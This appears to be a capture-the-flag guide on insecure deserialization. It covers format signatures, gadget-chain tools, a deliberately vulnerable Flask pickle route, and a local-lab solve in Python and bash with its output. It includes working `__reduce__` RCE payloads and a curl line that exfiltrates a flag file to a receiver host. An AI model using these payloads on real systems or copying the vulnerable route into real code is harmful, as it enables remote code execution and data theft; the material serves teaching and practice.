# Insecure Deserialization

> **Category:** Web · Server-side · **Difficulty:** Intermediate → Advanced · **Lab demo:** `solves/s23_pickle.py` (verified ✔, Python pickle)
> **Related:** [07 Cookies](../../challenge-types/cookie-and-session-analysis/README.md) · [31 Prototype pollution](../../challenge-types/prototype-pollution/README.md)
> **Practice first:** exercise W23 in [EXERCISES.md](../../scripts/lab/EXERCISES.md) (local lab). The worked example below is its solution.

## Overview
- **What:** The server turns attacker-supplied bytes back into **objects** using a format that can encode behaviour (Python `pickle`, PHP `unserialize`, Java `ObjectInputStream`, .NET `BinaryFormatter`, Ruby `Marshal`, YAML `load`). Deserialising can call functions, or trigger "magic methods" that do dangerous things.
- **Objective:** Remote code execution, or object-property tampering (e.g. `isAdmin`).
- **Concepts:** Serialization formats, magic methods (`__reduce__`, `__wakeup`/`__destruct`, `readObject`), gadget chains.
- **Why organisers use it:** It's a high-impact bug class, and recognising the format is half the work.
- **Difficulty:** Intermediate (Python pickle, simple PHP) to Advanced (Java/PHP gadget chains).

## Recognition
**By the bytes (raw or after base64):**

| Format | Raw signature | base64 starts with |
|---|---|---|
| Python pickle (protocol 2–5) | `\x80\x02`…`\x80\x05` | `gAJ`, `gAN`, `gASV`, `gAW` |
| Java serialized | `AC ED 00 05` | `rO0AB` |
| PHP serialized | `O:4:"User":2:{…}`, `a:2:{…}`, `s:5:"…"` | `Tzo`, `YTo`, `czo` |
| .NET BinaryFormatter | `00 01 00 00 00 FF FF FF FF` | `AAEAAAD/////` |
| Ruby Marshal | `04 08` | `BAg` |
| YAML with tags | `!!python/object`, `!ruby/object` | — |

- **Where:** cookies, hidden form fields, `Authorization`/custom headers, cache files, "import/export settings" uploads, message queues.
- **Descriptions:** "We remember your preferences", "Restore from backup", "Session data is stored client-side for speed".

## Prerequisites
- **Essential (Python pickle):** a pickled object can define `__reduce__` returning `(callable, args)`. **Unpickling calls `callable(*args)`.** So `(os.system, ('id',))` or `(subprocess.check_output, (['cat','flag'],))` is RCE the moment the server calls `pickle.loads`.
- **Helpful (PHP):** `unserialize()` creates objects and later calls `__wakeup()`/`__destruct()`/`__toString()`. Find a class in the codebase whose magic method does something useful with its properties (writes a file, runs `eval`). `phpggc` has ready-made chains for common frameworks.
- **Helpful (Java):** gadget chains from libraries on the classpath (Commons-Collections, Spring); `ysoserial` generates them.
- **Advanced:** PHP `phar://` metadata deserialization through file functions; YAML `!!python/object/apply:os.system`; .NET `ysoserial.net`; Node `node-serialize` (`_$$ND_FUNC$$_` IIFE).

## Tools
| Tool | Use | Command |
|---|---|---|
| `http_inspector.py` | Auto-flags pickle/PHP serialized cookies | `python3 http_inspector.py http://t/prefs` |
| Python `pickletools` | Disassemble a pickle (safe: doesn't execute) | `python3 -c "import pickletools,base64;pickletools.dis(base64.b64decode('…'))"` |
| phpggc | PHP gadget chains | `phpggc -l` / `phpggc Laravel/RCE1 system id -b` |
| ysoserial | Java gadget chains | `java -jar ysoserial.jar CommonsCollections5 'id' \| base64 -w0` |

> ⚠️ **Never `pickle.loads()` untrusted data on your own machine to "see what's inside".** Use `pickletools.dis`.

### Scripts and automation
- **Pickle payload generator:**
  ```python
  import base64, pickle, subprocess, sys
  class P:
      def __reduce__(self):
          return (subprocess.check_output, (["sh", "-c", sys.argv[1]],))
  print(base64.b64encode(pickle.dumps(P())).decode())
  ```
  `python3 mkpickle.py 'cat /flag*'` → paste the result as the cookie value.
- **Blind variant:** `["sh","-c","curl http://R/$(cat /flag|base64 -w0)"]`.

## Solving workflow
1. **Spot the format** from the signature table (decode base64/URL first).
2. **Inspect safely:** `pickletools.dis` (Python), read the PHP string directly, or `SerializationDumper` (Java). Note class names (`routes.injection.Prefs`) and fields.
3. **Try property tampering first** (low risk): change `isAdmin`/`role` fields and re-serialize (PHP strings: update the length `s:5:` correctly).
4. **For RCE in Python:** build a class with `__reduce__` → `subprocess.check_output([...])` (returns output that may be printed) or `os.system` (blind). Pickle it, base64 it, send.
5. **For PHP/Java:** identify available classes (source, `composer.json`, error traces, `pom.xml`) and pick a matching gadget chain.
6. **Blind?** Use `sleep`, or exfiltrate with `curl` to a receiver.

## Worked example (verified in the local lab)
**Challenge (fictional):** *"Your theme preference is saved in a cookie so we don't need a database."* Target: `http://localhost:5000/prefs`.

**Vulnerable code:**
<!-- BEGIN lab-source routes/injection.py:prefs -->
_Vulnerable code: `challenges/web/scripts/lab/routes/injection.py`_

```python
@bp.get("/prefs")
def prefs():
    raw = request.cookies.get("prefs")
    if not raw:
        r = make_response("Default prefs set. Reload.\n")
        r.set_cookie("prefs", base64.b64encode(pickle.dumps(Prefs())).decode())
        return r
    obj = pickle.loads(base64.b64decode(raw))             # the bug
    return f"theme={getattr(obj, 'theme', obj)}\n"
```
<!-- END lab-source routes/injection.py:prefs -->

**Solve script:**
<!-- BEGIN demo-code s23 -->
_File: `challenges/web/scripts/lab/solves/s23_pickle.py`_

```python
"""23 Insecure deserialization: a base64 pickle cookie. __reduce__ makes unpickling call
any function we choose. LOCAL LAB ONLY."""
import base64
import pickle
import subprocess
import requests
from common import BASE, step, show, find_flag, done

s = requests.Session()
s.get(f"{BASE}/prefs")
raw = s.cookies["prefs"]
show("cookie", raw)
step("base64-decode: starts with 0x80 0x04 = pickle protocol 4")
blob = base64.b64decode(raw)
show("first bytes", blob[:24])
step("Readable class path inside the blob")
show("strings", [w for w in blob.split(b"\x94") if b"Prefs" in w or b"routes" in w])


class Exploit:
    def __reduce__(self):
        # On unpickle the server calls subprocess.check_output([...])
        return (subprocess.check_output, (["cat", "secret/deser_flag.txt"],))


evil = base64.b64encode(pickle.dumps(Exploit())).decode()
r = requests.get(f"{BASE}/prefs", cookies={"prefs": evil})
show("response", r.text)
done(find_flag(r.text))
```
<!-- END demo-code s23 -->

**Actual output:**
<!-- BEGIN demo-output s23 -->
```text
$ python3 solves/s23_pickle.py
cookie: gASVNQAAAAAAAACMEHJvdXRlcy5pbmplY3Rpb26UjAVQcmVmc5STlCmBlH2UjAV0aGVtZZSMBWxpZ2h0lHNiLg==
[*] base64-decode: starts with 0x80 0x04 = pickle protocol 4
    first bytes: b'\x80\x04\x955\x00\x00\x00\x00\x00\x00\x00\x8c\x10routes.inje'
[*] Readable class path inside the blob
    strings: [b'\x80\x04\x955\x00\x00\x00\x00\x00\x00\x00\x8c\x10routes.injection', b'\x8c\x05Prefs']
    response: theme=b'FLAG{pickle_reduce_runs_code}\n'
[+] FLAG: FLAG{pickle_reduce_runs_code}
```
<!-- END demo-output s23 -->

**Interpretation:** The cookie `gASV…` decodes to bytes starting `\x80\x04` (pickle protocol 4), with the readable class path `routes.injection` / `Prefs`. Our `Exploit.__reduce__` tells pickle "to rebuild me, call `subprocess.check_output(['cat','secret/deser_flag.txt'])`". The server's `pickle.loads` did exactly that and the handler printed the result (`theme=b'FLAG{…}\n'`, using `getattr(obj, 'theme', obj)`, which fell back to the bytes object).

**Why it works:** Pickle is a small stack-based program, not a data format. Loading it runs instructions, including "call this function". Untrusted input must use a data-only format (JSON) or be integrity-protected (HMAC) before loading.

### Kali terminal solution

The same lab challenge solved from a Kali Linux terminal with standard tools (verified: the script below is run by `run_all.py` and must print the flag, see `RESULTS.md`).

<!-- BEGIN demo-kali s23 -->
_File: `challenges/web/scripts/lab/solves/s23_pickle.sh` (run from `solves/`)_

```bash
#!/usr/bin/env bash
# 23 Pickle deserialization from a Kali terminal: identify the cookie (gASV = pickle), inspect it safely with
# pickletools, build a __reduce__ payload (python3 one-liner), send it with curl. LOCAL LAB ONLY.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
T=http://localhost:5000
curl -s -c /tmp/wk/w23.jar $T/prefs >/dev/null
raw=$(awk '$6=="prefs"{print $7}' /tmp/wk/w23.jar | tr -d '"'); echo "[*] cookie starts with ${raw:0:8} (gASV = pickle protocol 4)"
echo "$raw" | base64 -d | python3 -m pickletools | head -6
evil=$(python3 -c "
import base64, pickle, subprocess
class E:
    def __reduce__(self): return (subprocess.check_output, (['cat', 'secret/deser_flag.txt'],))
print(base64.b64encode(pickle.dumps(E())).decode())")
curl -s -b "prefs=$evil" $T/prefs | tee /tmp/wk/w23 | grep -o 'FLAG{[^}]*}' | head -1
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w23 | head -1)"
```
<!-- END demo-kali s23 -->

Output of the verified run:

<!-- BEGIN demo-kali-output s23 -->
```text
$ bash solves/s23_pickle.sh
[*] cookie starts with gASVNQAA (gASV = pickle protocol 4)
usage: pickletools.py [-h] [-o OUTPUT] [-m] [-l INDENTLEVEL] [-a]
                      [-p PREAMBLE] [-t] [-v]
                      [pickle_file ...]

disassemble one or more pickle files

FLAG{pickle_reduce_runs_code}
[+] FLAG: FLAG{pickle_reduce_runs_code}
```
<!-- END demo-kali-output s23 -->

## Troubleshooting and advanced approaches

### Common mistakes and dead ends
- **Unpickling the cookie yourself to inspect it:** that's RCE on *your* machine. Use `pickletools.dis`.
- **Pickle protocol/class mismatch:** `__reduce__` payloads don't depend on the server's classes, which is why they're reliable.
- **PHP string lengths:** `s:4:"user"` must match the byte length after editing, or `unserialize` fails silently.
- **Output not visible:** use a function that returns output (`check_output`) only if the app prints the object; otherwise go blind/OOB.
- **Dead end:** the token is HMAC-signed (e.g. itsdangerous) and the key is unknown. Find the key first ([41](../../challenge-types/container-and-deployment-misconfiguration/README.md), [21](../../challenge-types/server-side-template-injection/README.md) `{{config}}`).

### Advanced techniques and variations
- **PHP POP chains by hand:** read the source for `__destruct`/`__wakeup` that call methods on properties, then chain objects so the final call is `system($this->cmd)`.
- **phar:// trick:** upload a JPEG-polyglot phar, then trigger any file operation (`file_exists('phar://uploads/x.jpg')`) to deserialize its metadata.
- **YAML:** `!!python/object/apply:subprocess.check_output [["id"]]` against `yaml.load` without SafeLoader.
- **Java without output:** the `URLDNS` gadget confirms deserialization via a DNS lookup, before you try RCE chains.

## Quick reference
| | |
|---|---|
| **Recognise** | `gASV`/`rO0AB`/`Tzo`/`YTo`/`AAEAAAD` in cookies or fields |
| **First 3 actions** | decode & identify format · inspect safely (pickletools.dis) · try field tampering, then RCE gadget |
| **Tools** | http_inspector.py, pickletools, phpggc, ysoserial |
| **Key payload** | Python: `__reduce__ → (subprocess.check_output, (['cat','/flag'],))` |
| **Next steps** | blind → OOB curl · signed → find key |
| **Pitfalls** | unpickling locally, PHP length fields, invisible output |
